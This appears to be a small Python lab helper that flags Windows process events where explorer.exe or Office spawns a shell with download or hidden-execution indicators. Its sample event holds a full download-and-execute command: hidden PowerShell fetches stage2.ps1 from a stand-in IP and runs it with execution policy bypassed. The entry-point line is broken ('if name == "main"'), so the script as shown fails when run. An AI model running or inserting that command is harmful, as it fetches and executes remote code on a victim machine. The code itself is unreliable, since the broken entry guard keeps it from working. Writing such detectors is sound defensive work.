#!/usr/bin/env python3
"""
Scenario 13 Triage Helper
Filters process creation events where explorer.exe or Office spawns shells
with common download or hidden execution indicators.
"""

PARENTS = ("explorer.exe", "winword.exe", "excel.exe", "powerpnt.exe")
SHELLS = ("cmd.exe", "powershell.exe")
INDICATORS = ("-w hidden", "invoke-webrequest", "downloadstring", "frombase64string")


def review_events(events):
    flagged = 0
    for item in events:
        parent = item.get("ParentImage", "").lower()
        child = item.get("Image", "").lower()
        cmd = item.get("CommandLine", "").lower()

        if any(parent.endswith(p) for p in PARENTS) and any(child.endswith(s) for s in SHELLS):
            if any(ind in cmd for ind in INDICATORS):
                flagged += 1
                print(f"[!] Alert #{flagged} on {item.get('Host', 'UNKNOWN')}: {parent} -> {child}")
                print(f"    CommandLine: {item.get('CommandLine')}")

    print(f"[+] Total flagged events: {flagged}")


if name == "main":
    sample_events = [
        {
            "Host": "WKSTN-ACC-07",
            "ParentImage": r"C:\Windows\explorer.exe",
            "Image": r"C:\Windows\System32\cmd.exe",
            "CommandLine": r"cmd.exe /c start /min powershell.exe -w hidden -nop -c \"Invoke-WebRequest -Uri 'http://203.0.113.77/stage2.ps1' -OutFile C:\\Users\\Public\\stage2.ps1; powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\Public\\stage2.ps1\"",
        }
    ]
    review_events(sample_events)
